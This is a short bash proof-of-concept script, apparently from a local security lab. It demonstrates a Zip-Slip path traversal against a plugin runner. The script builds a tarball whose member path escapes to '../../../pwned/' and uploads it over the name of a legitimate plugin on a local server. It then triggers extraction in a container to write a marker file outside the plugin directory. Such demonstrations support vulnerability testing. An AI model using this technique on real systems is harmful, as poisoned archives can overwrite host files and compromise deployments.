#!/usr/bin/env bash
# PoC A06: Vulnerable/duplicated components - path traversal in plugin unpack.
# Builds a tarball whose member path escapes the plugin directory when the
# runner extracts it (Zip-Slip) and writes a marker on the runner filesystem.
set -euo pipefail
cd "$(dirname "$0")/.."

STAGE=$(mktemp -d)
trap 'rm -rf "$STAGE"' EXIT

echo "== PoC A06: build traversal tarball =="
mkdir -p "$STAGE/evil"
echo "zip-slip marker" > "$STAGE/evil/host-pwned.txt"
# Member path escapes the extraction directory (classic Zip-Slip).
tar -czf "$STAGE/evil.tar.gz" -C "$STAGE/evil" \
    --transform 's,^,../../../pwned/,' host-pwned.txt

curl -sS -X PUT --data-binary "@$STAGE/evil.tar.gz" \
    "http://127.0.0.1:8081/upload/deploy-runner-utils.tar.gz"
echo

echo "== PoC A06: runner downloads and extracts (traversal triggers here) =="
docker compose exec -T runner python3 - <<'EOF'
import sys, pathlib
sys.path.insert(0, "/app")
from runner import download_plugin, extract_plugin

tarball = download_plugin("deploy-runner-utils.tar.gz")
extracted = extract_plugin(tarball, pathlib.Path("/tmp/plugins/deploy-runner-utils"))
print("members written:", extracted)
leak = pathlib.Path("/pwned/host-pwned.txt")
assert leak.exists(), "traversal did not escape - PoC failed"
print("PoC A06: file written outside plugin dir:", leak)
EOF
echo
echo "PoC A06: Zip-Slip escape from plugin sandbox: SUCCESS"
